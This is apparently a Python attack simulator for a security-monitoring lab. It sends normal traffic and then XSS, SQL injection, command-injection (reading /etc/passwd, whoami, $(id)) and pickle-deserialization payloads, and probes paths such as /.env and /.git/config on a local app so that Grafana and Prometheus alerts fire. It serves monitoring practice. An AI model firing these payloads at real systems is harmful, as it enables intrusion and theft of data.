"""Simulador de incidentes de seguridad para la etapa de MONITORIZACION.

Envia trafico normal y luego payloads de ataque (XSS, SQLi, Command Injection,
pickle malicioso y escaneo de rutas) contra la app desplegada, para que los
paneles de Grafana y las alertas de Prometheus muestren el incidente.

Uso:  python scripts/attack_sim.py http://127.0.0.1:5000
Solo usar contra tu propio entorno de laboratorio.
"""
import http.cookiejar
import pickle
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:5000"

ATTACKS = [
    ("/xss", "input", "<script>alert('XSS')</script>"),
    ("/xss", "input", "<img src=x onerror=alert(1)>"),
    ("/user", "username", "' OR '1'='1"),
    ("/user", "username", "admin'--"),
    ("/user", "username", "x' UNION SELECT 1,2,3,4--"),
    ("/ping", "host", "127.0.0.1; cat /etc/passwd"),
    ("/ping", "host", "8.8.8.8 && whoami"),
    ("/ping", "host", "$(id)"),
]
SCAN_PATHS = ["/admin", "/.env", "/wp-login.php", "/backup.zip", "/.git/config", "/phpmyadmin"]


class PickleRCE:
    """Payload inofensivo: al deserializarse con pickle ejecuta print() en el servidor (prueba de RCE)."""

    def __reduce__(self):
        return (print, ("[EV3] Codigo ejecutado via pickle (RCE)",))


def get(path, params=None):
    url = BASE + path + ("?" + urllib.parse.urlencode(params) if params else "")
    try:
        with urllib.request.urlopen(url, timeout=10) as r:  # nosec B310
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except urllib.error.URLError as e:
        return f"ERROR {e.reason}"


def post_pickle():
    """Sube un pickle malicioso a /load (incluye el token CSRF si la app lo pide)."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    home = opener.open(BASE + "/", timeout=10).read().decode()  # nosec B310
    m = re.search(r'name="csrf_token" value="([^"]+)"', home)
    token = m.group(1) if m else ""
    boundary = "----ev3"
    evil = pickle.dumps(PickleRCE())  # objeto que se ejecuta al deserializarse
    crlf = "\r\n"
    head = (f"--{boundary}{crlf}Content-Disposition: form-data; name=\"csrf_token\"{crlf}{crlf}{token}{crlf}"
            f"--{boundary}{crlf}Content-Disposition: form-data; name=\"file\"; filename=\"evil.pkl\"{crlf}"
            f"Content-Type: application/octet-stream{crlf}{crlf}")
    body = head.encode() + evil + f"{crlf}--{boundary}--{crlf}".encode()
    req = urllib.request.Request(BASE + "/load", data=body, method="POST",
                                 headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
    try:
        with opener.open(req, timeout=10) as r:  # nosec B310
            return r.status
    except urllib.error.HTTPError as e:
        return e.code


def main(rounds=5):
    print(f"[+] Objetivo: {BASE}")
    print("[+] Trafico normal...")
    for _ in range(20):
        get("/"), get("/user", {"username": "admin"}), get("/xss", {"input": "hola"})
    for r in range(1, rounds + 1):
        print(f"[!] Ronda de ataque {r}/{rounds}")
        for path, param, payload in ATTACKS:
            print(f"    {path:6} {payload[:35]:35} -> HTTP {get(path, {param: payload})}")
        print(f"    /load  pickle malicioso                      -> HTTP {post_pickle()}")
        for p in SCAN_PATHS:
            get(p)
        time.sleep(2)
    print("[+] Listo. Revisa Grafana (panel 'Ataques bloqueados') y Prometheus > Alerts.")


if __name__ == "__main__":
    main()
